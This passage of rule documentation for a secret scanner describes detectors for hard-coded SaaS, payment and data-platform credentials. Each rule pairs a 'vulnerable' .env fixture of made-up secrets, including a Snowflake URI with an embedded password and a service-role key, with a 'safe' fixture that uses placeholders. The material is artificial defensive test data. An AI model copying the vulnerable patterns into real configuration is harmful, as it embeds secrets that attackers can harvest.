OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_SALESFORCE_SECRET

**Salesforce Session Token or Client Secret**

Detects Salesforce session tokens (`00D...!A...`) and Connected App client secrets with revocation guidance.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_SALESFORCE_SECRET"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_AUTH0_SECRET

**Auth0 Client Secret**

Detects Auth0 Application client secrets (`AUTH0_CLIENT_SECRET`, Auth0 `clientSecret`) while exempting public client IDs.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_AUTH0_SECRET"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_OKTA_TOKEN

**Okta API Token**

Detects Okta `SSWS` API tokens and `OKTA_API_TOKEN` credentials with direct Okta revocation instructions.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Shell
- **Disable:** `disabledRules: ["SEC_SAAS_OKTA_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_ZENDESK_TOKEN

**Zendesk API or OAuth Token**

Detects Zendesk `&lt;email&gt;/token:&lt;secret&gt;` Basic auth and API/OAuth token assignments with revocation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Shell
- **Disable:** `disabledRules: ["SEC_SAAS_ZENDESK_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_SHOPIFY_TOKEN

**Shopify Access Token or Shared Secret**

Detects Shopify Admin/Custom/Private App tokens and shared secrets (`shpat_`, `shpca_`, `shppa_`, `shpss_`) with revocation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_SHOPIFY_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_NOTION_TOKEN

**Notion Integration Token**

Detects Notion integration tokens (`ntn_...`, `secret_...`, `NOTION_TOKEN`) with Notion integrations revocation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_NOTION_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_PAY_RAZORPAY_SECRET

**Razorpay Key Secret**

Detects Razorpay live secrets (CRITICAL) and test/sandbox secrets (LOW) while ignoring public Key IDs (`rzp_live_*`, `rzp_test_*`).

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_RAZORPAY_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_DATABRICKS_TOKEN

**Databricks Personal Access Token**

Detects Databricks personal access tokens (`dapi...`, `DATABRICKS_TOKEN`, `.databrickscfg` `token`) that grant workspace access.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Python, JavaScript, TypeScript, YAML
- **Disable:** `disabledRules: ["SEC_DATA_DATABRICKS_TOKEN"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_PAYTM_SECRET

**Paytm Merchant Secret Key**

Detects Paytm live merchant keys (CRITICAL) and staging/sandbox keys (LOW) while ignoring public merchant IDs (`PAYTM_MID`).

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_PAY_PAYTM_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
SQUARE_SANDBOX_APP_ID=sandbox-sq0idb-PublicSandboxAppId123
SQUARE_LOCATION_ID=L0CATION123456
SQUARE_ACCESS_TOKEN=<SQUARE_ACCESS_TOKEN>
ADYEN_CLIENT_KEY=pub_v2_8116000000000000000000000000
ADYEN_API_KEY=${ADYEN_API_KEY}
CASHFREE_APP_ID=CF123456789PUBLICAPPID
CASHFREE_PAYMENT_SESSION_ID=session_public_demo_9988776655
CASHFREE_SECRET_KEY=placeholder_cashfree_secret
```

### SEC_DATA_SNOWFLAKE_CREDENTIALS

**Snowflake Connection String Password**

Flags Snowflake connection URIs, JDBC/ODBC connection strings, and password variables containing embedded warehouse credentials.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, Python, Java, JavaScript, TypeScript
- **Disable:** `disabledRules: ["SEC_DATA_SNOWFLAKE_CREDENTIALS"]` (family flag: `dataPlatformRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/data-platforms.vulnerable.env`](../src/lib/rules/fixtures/data-platforms.vulnerable.env)):

```dotenv
DATABRICKS_TOKEN=dbx_workspace_token_prod_99887766aabb
SNOWFLAKE_URL=snowflake://etl_svc:SnowflakeProdPass9988!@acme-org.snowflakecomputing.com/analytics
ELASTICSEARCH_API_KEY=elastic_prod_bulk_read_key_9988776655
KAFKA_SASL_USERNAME=svc-orders-producer
KAFKA_SASL_PASSWORD=KafkaSaslBrokerPass998877!
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=atlas-priv-99887766-5544-3322-1100-aabbccddeeff
PLANETSCALE_SERVICE_TOKEN=pscale_prod_token_secret_9988776655
SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoic2VydmljZV9yb2xlIiwiaWF0IjoxNzAwMDAwMDAwfQ.DemoServiceRoleSignature99887766
```

**Safe example** ([`src/lib/rules/fixtures/data-platforms.safe.env`](../src/lib/rules/fixtures/data-platforms.safe.env)):

```dotenv
DATABRICKS_HOST=https://adb-1234567890.1.azuredatabricks.net
DATABRICKS_TOKEN=${DATABRICKS_TOKEN}
SNOWFLAKE_URL=snowflake://etl_svc@acme-org.snowflakecomputing.com/analytics?authenticator=externalbrowser
SNOWFLAKE_PASSWORD=${SNOWFLAKE_PASSWORD}
ELASTICSEARCH_URL=https://search.internal.example:9200
ELASTICSEARCH_API_KEY=placeholder_elastic_api_key
KAFKA_SECURITY_PROTOCOL=SASL_SSL
KAFKA_SASL_MECHANISM=OAUTHBEARER
KAFKA_SASL_USERNAME=svc-orders-producer
MONGODB_ATLAS_PUBLIC_KEY=abcd1234
MONGODB_ATLAS_PRIVATE_KEY=your_atlas_private_key_here
PLANETSCALE_ORG=acme-analytics
DATABASE_URL=mysql://${DB_USER}:${DB_PASS}@aws.connect.psdb.cloud/app?sslaccept=strict
SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
NEXT_PUBLIC_SUPABASE_ANON_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRlbW8iLCJyb2xlIjoiYW5vbiIsImlhdCI6MTcwMDAwMDAwMH0.DemoAnonPublicSignature99887766
SUPABASE_PUBLISHABLE_KEY=sb_publishable_demo_public_key_1234567890
```

### SEC_PAY_PAYPAL_SECRET

**PayPal Client Secret**

Detects PayPal live client secrets and `access_token$production$` tokens (CRITICAL) and sandbox secrets (LOW) while ignoring public client IDs.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, Shell
- **Disable:** `disabledRules: ["SEC_PAY_PAYPAL_SECRET"]` (family flag: `paymentGatewayRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/payment-gateways.vulnerable.env`](../src/lib/rules/fixtures/payment-gateways.vulnerable.env)):

```dotenv
RAZORPAY_KEY_SECRET=rzp_prod_secret_9988776655aabb
RAZORPAY_TEST_SECRET=rzp_sandbox_secret_9988776655aabb
PAYTM_MERCHANT_KEY=paytm_live_merchant_secret_9988776655
PAYTM_SANDBOX_KEY=paytm_staging_secret_9988776655
PAYPAL_LIVE_SECRET=paypal_prod_client_secret_9988776655
PAYPAL_SANDBOX_SECRET=paypal_sandbox_secret_9988776655
PLAID_PRODUCTION_SECRET=plaid_live_api_secret_9988776655
PLAID_SANDBOX_SECRET=plaid_sandbox_api_secret_9988776655
SQUARE_PRODUCTION_TOKEN=sq_live_access_token_9988776655
SQUARE_SANDBOX_ACCESS_TOKEN=sq_sandbox_access_token_9988776655
ADYEN_LIVE_API_KEY=adyen_prod_api_key_9988776655
ADYEN_SANDBOX_API_KEY=adyen_sandbox_api_key_9988776655
CASHFREE_LIVE_SECRET=cf_live_client_secret_9988776655
CASHFREE_SANDBOX_SECRET=cf_sandbox_client_secret_9988776655
```

**Safe example** ([`src/lib/rules/fixtures/payment-gateways.safe.env`](../src/lib/rules/fixtures/payment-gateways.safe.env)):

```dotenv
RAZORPAY_KEY_ID=rzp_live_AbCdEf12345678
RAZORPAY_TEST_KEY_ID=rzp_test_AbCdEf12345678
RAZORPAY_KEY_SECRET=${RAZORPAY_KEY_SECRET}
PAYTM_MID=MERCHANT_ID_123456
PAYTM_WEBSITE=WEBSTAGING
PAYTM_MERCHANT_KEY=your_paytm_key_placeholder
PAYPAL_CLIENT_ID=AV_PublicClientId_Example_123456
PAYPAL_CLIENT_SECRET=placeholder_paypal_secret
PLAID_CLIENT_ID=5f8d9c0b1a2b3c4d5e6f7a8b
PLAID_LINK_TOKEN=link-sandbox-11111111-2222-3333-4444-555555555555
PLAID_SECRET=${PLAID_SECRET}
SQUARE_APPLICATION_ID=sq0idp-PublicAppId1234567890
